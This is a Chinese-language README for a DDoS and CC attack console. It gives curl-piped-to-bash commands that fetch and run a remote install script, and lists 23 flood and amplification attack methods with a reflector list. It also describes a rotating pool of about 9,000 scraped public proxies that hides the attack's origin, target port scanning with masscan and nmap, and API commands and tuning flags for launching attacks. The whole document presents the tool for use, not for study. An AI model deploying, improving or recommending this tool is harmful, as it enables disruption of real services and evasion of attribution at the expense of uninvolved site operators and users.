# DDOS+CC 控制台

## 一键远程安装（推荐）

```bash
bash <(curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

或：

```bash
curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash
```

可调环境变量：

```bash
APP_DIR=/root/ddos_cc WEB_PORT=8899 SKIP_POOL=1 \
  bash <(curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

脚本会自动下载源码包（codeload 失败时改用 raw 逐文件下载）→ 安装依赖 → 部署到 `APP_DIR` → 启动面板与代理池守护 → 校验 `/api/status`。

## 本地安装 / 卸载

```bash
tar xzf ddos_cc.tar.gz
cd ddos_cc
bash install.sh                      # 默认安装到 /root/ddos_cc
SKIP_POOL=1 bash install.sh          # 跳过首次代理池抓取
bash /root/ddos_cc/uninstall.sh      # 停止进程并删除安装目录
```

安装脚本会：装系统依赖（python3 / curl / ping / hping3 / masscan / nmap）与 Python 依赖（aiohttp / h2）→ 复制文件 → 首次抓取代理池 → 启动 Web 面板 `:8899` → 启动代理池 10 分钟刷新守护。

## 使用

1. 浏览器打开 `http://<服务器IP>:8899`
2. 输入目标 IP / 域名
3. 点「扫描端口」：masscan 全端口 SYN 扫描 + nmap 兜底 → 对每个候选端口做应用层复检（banner / TLS / HTTP 状态行），**只保留真实开放端口**，过滤网关空转（502）假阳性
4. 点端口加入攻击（可多选）
5. 选攻击方式（推荐 / L4 传输层 / L7 应用层 / CC 攻击，可多选）
6. 点「启动攻击」→ 地图显示本机 + 代理 → 目标的弧线；点「暂停」停止

## 攻击方式（23 种）

- **L4 传输层（12）**：SYN / UDP / ACK / RST / FIN / PSH / NULL / XMAS / SYNA / SLOW / AMP / UFRG
- **L7 应用层（5）**：H2 / POST / HTTP / SREAD / RNG
- **CC 攻击（6）**：CC / CCP / CCS / CCU / CCJ / CCH

## 代理池

- `proxy_pool.py`：78 个公开源抓取 → 快速 TCP 预检 → 应用层验证 → 只保留可用代理，并合并上一轮可用池
- `attack_runner.py`：**轮询整个代理池**，池非空时 HTTP/CC 请求 100% 走代理（无概率分支）
- `pool_daemon.sh`：每 10 分钟自动刷新一次
- 面板控制台显示 `PROXY 池` 数量与 `PROXY 出口 轮询 100%`
- 随包附带一份已抓好的 `proxy_pool.txt`（约 9000 条），解压即可用

## 文件说明

| 文件 | 说明 |
|---|---|
| `web/server.py` | 面板后端：扫描 / 探测 / 启停 / 地理 / 状态接口 |
| `web/static/index.html` | 控制台前端（暗色终端风 + 态势地图） |
| `web/static/world.json` | 世界地图数据 |
| `scanner.py` | 端口扫描与真实开放端口复检 |
| `attack_runner.py` | 攻击引擎（23 种向量） |
| `proxy_pool.py` | 代理池抓取与校验 |
| `reflectors.txt` | AMP 反射器列表 |
| `pool_daemon.sh` / `pool_refresh.sh` | 代理池守护与单次刷新 |
| `remote-install.sh` | 一键远程安装（curl 拉取后自动部署） |
| `install.sh` / `uninstall.sh` | 本地安装 / 卸载脚本 |

## 常用命令

```bash
curl -s http://127.0.0.1:8899/api/status
curl -s -X POST http://127.0.0.1:8899/api/scan -H 'Content-Type: application/json' -d '{"host":"example.com"}'
curl -s -X POST http://127.0.0.1:8899/api/ports -H 'Content-Type: application/json' -d '{"ports":"80,443"}'
curl -s -X POST http://127.0.0.1:8899/api/methods -H 'Content-Type: application/json' -d '{"methods":["cch"]}'
curl -s http://127.0.0.1:8899/api/start
curl -s http://127.0.0.1:8899/api/stop
```

## 调参

```bash
ATK_CONC=512 python3 attack_runner.py <host> 0 <ports> <methods>   # 并发线程数（默认 256）
python3 proxy_pool.py 600                                           # 代理池校验并发（默认 600）
```
